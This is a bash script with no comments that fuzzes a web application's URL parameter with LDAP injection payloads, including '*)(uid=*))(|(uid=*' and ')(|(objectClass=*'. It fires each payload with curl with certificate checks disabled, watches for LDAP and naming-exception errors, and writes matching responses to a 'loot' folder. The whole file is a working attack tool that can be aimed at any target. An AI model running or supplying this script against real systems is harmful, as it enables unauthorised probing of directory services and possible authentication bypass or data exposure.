#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
case "$U" in *FUZZ*) ;; *) U="${U%/}?FUZZ=" ;; esac
while read -r P; do
  E=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$P")
  B=$(curl -sk -m 20 "${U//FUZZ/$E}" 2>/dev/null)
  if grep -qiE 'ldap|javax\.naming|invalid dn|namingexception|objectclass|directory service' <<<"$B"; then
    echo "LDAP $P"; echo "$B" > "$L/ldap-$(date +%H%M%S).txt"
  else echo "-    $P"; fi
done <<'EOF'
*
*)(uid=*))(|(uid=*
admin*
)(|(objectClass=*
*))(|(cn=*
EOF
